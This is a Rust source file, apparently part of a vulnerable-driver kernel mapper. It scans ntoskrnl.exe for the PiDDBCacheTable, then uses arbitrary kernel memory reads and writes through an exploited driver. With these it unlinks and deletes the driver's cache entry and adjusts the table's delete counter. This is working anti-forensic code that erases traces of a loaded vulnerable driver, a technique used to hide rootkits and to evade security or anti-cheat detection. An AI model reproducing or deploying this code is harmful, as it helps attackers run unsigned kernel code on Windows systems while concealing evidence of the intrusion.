use std::mem::offset_of;
use iced_x86::{Decoder, DecoderOptions};
use peload_rs::backend::LoaderBackend;
use winkernl_rs::sys::{LIST_ENTRY, NTSTATUS, RTL_AVL_TABLE, ULONG, UNICODE_STRING};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::helper::to_wide;
use crate::mapper::err::MapErr;
use crate::mapper::module::get_module_from_modules;
use crate::mapper::VulnDriverMap;


#[repr(C)]
#[derive(Default)]
pub struct PiDDBCacheEntry {
    pub list: LIST_ENTRY,
    pub driver_name: UNICODE_STRING,
    pub time_date_stamp: u32,
    pub load_status: NTSTATUS,
    pub shim_data: [u8; 16],
}


struct PatternSearch {
    pattern: Vec<Option<u8>>,
    offset: usize,
}



impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn find_and_delete_piddbcache_avl(&mut self, cache_table: u64, timestamp: u32, name: &str) -> Result<*const PiDDBCacheEntry, MapErr<T::E>> {
        let mut driver_name_w = to_wide(name);
        let char_count = driver_name_w.len() - 1;
        let length_bytes = (char_count * size_of::<u16>()) as u16;
        let max_length_bytes = (driver_name_w.len() * size_of::<u16>()) as u16;

        let mut lookup_entry = PiDDBCacheEntry {
            driver_name: UNICODE_STRING {
                Length: length_bytes,
                MaximumLength: max_length_bytes,
                Buffer: driver_name_w.as_mut_ptr(),
            },
            time_date_stamp: timestamp,
            ..Default::default()
        };
        self.call_rtl_lookup_elm(cache_table as _, &mut lookup_entry)
    }

    pub fn clear_piddb_cache(&mut self) -> Result<(), MapErr<T::E>> {
        let ntfile = std::fs::read(r"C:\Windows\System32\ntoskrnl.exe").map_err(MapErr::ReadFile)?;
        let ntospe = goblin::pe::PE::parse(&ntfile).map_err(MapErr::ParsePe)?;

        let piddb_cache_table_pat = [
            PatternSearch {
                pattern: vec![Some(0x66), Some(0x03), Some(0xD2), Some(0x48), Some(0x8D), Some(0x0D)],
                offset: 0,
            },
            PatternSearch {
                pattern: vec![Some(0x48), Some(0x8B), Some(0xF9), Some(0x33), Some(0xC0), Some(0x48), Some(0x8D), Some(0x0D)],
                offset: 2,
            },
        ];

        let mut piddb_cache_table = None;
        for (_, search) in piddb_cache_table_pat.iter().enumerate() {
            if let Some(address) = self.find_pattern_in_section("PAGE", &search.pattern)? {
                piddb_cache_table = Some(address + search.offset as u64);
                break;
            }
        }
        let piddb_table_insn = piddb_cache_table.ok_or(MapErr::PidbCacheNotFound)?;
        let mut buf_insn = [0u8; 160];
        self.vuln_read_memory(VirtAddr::new(piddb_table_insn), &mut buf_insn)?;
        let mut dec = Decoder::with_ip(64, &buf_insn, piddb_table_insn, DecoderOptions::NONE);
        let mut cache_table = None;
        for _ in 0..10 {
            let insn = dec.decode();
            if insn.is_ip_rel_memory_operand() {
                cache_table = Some(insn.ip_rel_memory_address());
                break;
            }
        }
        let cache_table = cache_table.ok_or(MapErr::PiddbCacheInvalid)?;

        let timestamp = ntospe.header.coff_header.time_date_stamp;
        let drv_name = self.name.clone();
        let finded = self.find_and_delete_piddbcache_avl(cache_table, timestamp, &drv_name)?;
        if finded.is_null() {
            return Err(MapErr::PiddbEntryNotFound);
        }
        let finded = finded as u64;
        let list = self.read_memory_t::<LIST_ENTRY>(finded + offset_of!(PiDDBCacheEntry, list) as u64)?;

        let back = list.Blink as u64;
        let next = list.Flink as u64;
        self.write_memory_t(back + offset_of!(LIST_ENTRY, Flink) as u64, next)?;
        self.write_memory_t(next + offset_of!(LIST_ENTRY, Blink) as u64, back)?;

        let res = self.call_rtl_delete_elm(cache_table as _, finded as _)?;
        if !res {
            return Err(MapErr::PiddbDeleteEntry);
        }

        let delete_count_addr = cache_table + offset_of!(RTL_AVL_TABLE, DeleteCount) as u64;
        let delete_count = self.read_memory_t::<ULONG>(delete_count_addr)?;
        if delete_count > 0 {
            self.write_memory_t(delete_count_addr, delete_count - 1)?;
        }
        Ok(())
    }


    pub fn find_pattern_in_section(&self, sec_name: &str, pattern: &[Option<u8>]) -> Result<Option<u64>, MapErr<T::E>> {
        let module = get_module_from_modules("ntoskrnl.exe", &self.loaded).map_err(MapErr::GetModule)?;
        let kernel_base = module.img_base;

        let file = std::fs::read(r"C:\Windows\System32\ntoskrnl.exe").map_err(MapErr::ReadFile)?;
        let pe = goblin::pe::PE::parse(&file).unwrap();

        let pattern_len = pattern.len();
        if pattern_len == 0 {
            return Ok(None);
        }

        for section in &pe.sections {
            let current_sec_name = section.name().unwrap_or("");

            if current_sec_name == sec_name {
                let sec_bytes = section.data(&file).unwrap().unwrap();
                if sec_bytes.len() < pattern_len {
                    return Ok(None);
                }
                for i in 0..=(sec_bytes.len() - pattern_len) {
                    let mut finded = true;
                    for j in 0..pattern_len {
                        if let Some(pat_byte) = pattern[j] {
                            if sec_bytes[i + j] != pat_byte {
                                finded = false;
                                break;
                            }
                        }
                    }
                    if finded {
                        let rva = section.virtual_address as u64 + i as u64;
                        let k_addr = kernel_base + rva;
                        return Ok(Some(k_addr));
                    }
                }
            }
        }
        Ok(None)
    }
}